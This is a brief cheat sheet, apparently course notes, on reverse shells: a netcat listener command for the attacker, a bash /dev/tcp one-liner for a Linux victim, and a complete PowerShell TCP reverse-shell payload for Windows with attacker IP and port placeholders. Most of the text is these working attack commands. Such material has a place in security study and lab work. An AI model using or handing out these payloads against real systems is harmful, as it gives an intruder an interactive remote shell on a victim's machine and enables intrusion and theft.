A reverse shell is a shell where the attacker is a listener that makes the victim create a remote connection to the listener, creating a command shell that the attacker can use on the victim. 

### Attacker

NC was used for this week
`nc -nlv -p <port>`

-n: numeric IP address
-l: listens
-v: verbose
-p: port

### Victim

`/bin/bash -i >& /dev/tcp/<attacker ip>/<attacker listening port> 0>&1`


Windows:
`$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`

Replace ATTACKERIP and ATTACKERPORT with attacker's IP and port.
